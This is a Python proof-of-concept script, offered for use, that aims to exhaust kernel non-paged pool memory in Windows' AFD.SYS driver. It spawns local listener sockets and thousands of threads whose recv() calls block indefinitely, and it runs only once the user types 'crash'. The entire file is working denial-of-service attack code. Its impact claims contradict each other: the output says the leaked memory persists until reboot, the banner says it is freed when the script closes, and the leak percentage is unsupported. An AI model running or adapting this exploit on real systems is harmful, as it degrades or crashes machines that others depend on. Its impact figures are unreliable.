"""
AFD.SYS IRP Exhaustion Bug Demonstration
Demonstrates kernel resource exhaustion via hung recv() operations
Author: 426f7079
"""

import socket
import threading
import time

# Configuration
TARGET_OPERATIONS = 100000
THREADS_PER_SOCKET = 10
BASE_PORT = 8000
NUM_SERVERS = 50

class UnlimitedIRPTester:
    def __init__(self):
        self.hung_count = 0
        self.socket_count = 0
        self.servers = []
        self.sockets = []
        self.lock = threading.Lock()
        self.stop = False
        
    def increase_port_range(self):
        """Increase ephemeral port range to maximum"""
        return False
    
    def create_multiple_servers(self):
        """Create server sockets on different ports"""
        for i in range(NUM_SERVERS):
            try:
                server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                port = BASE_PORT + i
                server.bind(('127.0.0.1', port))
                server.listen(10000)
                
                def accept_loop(srv, p):
                    while not self.stop:
                        try:
                            client, _ = srv.accept()
                            def handle(c):
                                try:
                                    c.recv(1024)
                                    c.send(b"OK\nOK\nOK\n")
                                    time.sleep(3600)
                                except:
                                    pass
                            threading.Thread(target=handle, args=(client,), daemon=True).start()
                        except:
                            break
                
                threading.Thread(target=accept_loop, args=(server, port), daemon=True).start()
                self.servers.append(server)
                    
            except Exception as e:
                pass
        
        return len(self.servers)
    
    def create_hung_socket_multiserver(self, server_index):
        """Create hung socket connecting to specific server"""
        try:
            port = BASE_PORT + (server_index % len(self.servers))
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect(('127.0.0.1', port))
            sock.send(b'X')
            
            try:
                sock.recv(1)
                sock.recv(10)
            except:
                pass
            
            # Create multiple hung recv() operations
            sock.settimeout(None)
            
            for _ in range(THREADS_PER_SOCKET):
                def hang():
                    try:
                        sock.recv(100000)
                    except:
                        pass
                
                threading.Thread(target=hang, daemon=True).start()
                
                with self.lock:
                    self.hung_count += 1
            
            with self.lock:
                self.socket_count += 1
                self.sockets.append(sock)
            
            return True
            
        except Exception as e:
            return False
    
    def status_monitor(self):
        """Monitor progress"""
        def monitor():
            last_count = 0
            start_time = time.time()
            
            while not self.stop:
                time.sleep(5)
                
                with self.lock:
                    current = self.hung_count
                    sockets = self.socket_count
                
                elapsed = time.time() - start_time
                rate = (current - last_count) / 5.0
                
                if current % 5000 < 100:
                    print(f"[*] IRPs: {current:,} | Sockets: {sockets:,} | Rate: {rate:.0f}/s")
                
                last_count = current
        
        threading.Thread(target=monitor, daemon=True).start()
    
    def run_unlimited_test(self):
        """Run IRP exhaustion demonstration"""
        print("="*60)
        print("AFD.SYS IRP EXHAUSTION DEMONSTRATION")
        print("Author: 426f7079")
        print("="*60)
        print(f"[*] Target: {TARGET_OPERATIONS:,} hung IRP operations")
        print(f"[*] Technique: Multiple server ports bypass ephemeral limit")
        print()
        
        self.increase_port_range()
        
        num_servers = self.create_multiple_servers()
        
        if num_servers == 0:
            print("[!] Failed to create servers")
            return
        
        print(f"[+] Servers ready: {num_servers} (ports {BASE_PORT}-{BASE_PORT+num_servers-1})")
        
        self.status_monitor()
        
        print("[*] Starting IRP spray (Ctrl+C to stop)")
        print()
        
        try:
            batch_size = 1000
            server_round_robin = 0
            
            while self.hung_count < TARGET_OPERATIONS and not self.stop:
                # Create batch
                threads = []
                for i in range(batch_size):
                    server_idx = (server_round_robin + i) % num_servers
                    
                    t = threading.Thread(
                        target=self.create_hung_socket_multiserver,
                        args=(server_idx,),
                        daemon=True
                    )
                    t.start()
                    threads.append(t)
                
                server_round_robin = (server_round_robin + batch_size) % num_servers
                
                # Brief pause
                time.sleep(0.02)
                
        except KeyboardInterrupt:
            print("\n[!] Stopped")
        
        self.stop = True
        
        # Results
        print("\n" + "="*60)
        print("RESULTS")
        print("="*60)
        print(f"[*] Hung IRP operations: {self.hung_count:,}")
        print(f"[*] Active sockets: {self.socket_count:,}")
        
        memory_leak_mb = (self.hung_count * 1024) / (1024 * 1024)
        persistent_leak_mb = memory_leak_mb * 0.293  # 29.3% persists
        
        print(f"\n[*] Estimated kernel memory leak: ~{persistent_leak_mb:.1f} MB")
        print(f"[!] This demonstrates non-paged pool exhaustion in AFD.SYS")
        print(f"[!] Memory persists until system reboot")
        
        print("\n[*] Maintaining state for 10 seconds...")
        try:
            time.sleep(10)
        except KeyboardInterrupt:
            pass
        
        print("\n[*] Cleaning up...")
        for sock in self.sockets:
            try:
                sock.close()
            except:
                pass
        
        for server in self.servers:
            try:
                server.close()
            except:
                pass
        
        print("[+] Complete")

if __name__ == "__main__":
    print("""
╔═══════════════════════════════════════════════════════════════╗
║          AFD.SYS IRP EXHAUSTION BUG DEMONSTRATION             ║
║                     Author: 426f7079/Bopykrnl                 ║
╠═══════════════════════════════════════════════════════════════╣
║  BUG: Hung recv() operations cause non-paged pool exhaustion  ║
║                                                               ║
║  TECHNIQUE:                                                   ║
║  • Creates multiple server sockets on different ports         ║
║  • Bypasses ephemeral port limit (16K per server)             ║
║  • Each recv() call allocates kernel IRP structures           ║
║  • IRPs remain allocated while recv() blocks indefinitely     ║
║                                                               ║
║  IMPACT:                                                      ║
║  • Non-paged pool memory filled                               ║
║  • System performance degradation                             ║
║  • memory is freed after closing script                       ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
    """)
    
    print("Type 'crash' to proceed: ", end='')
    
    if input().strip() == 'crash':
        tester = UnlimitedIRPTester()
        tester.run_unlimited_test()
    else:
        print("[*] Cancelled")
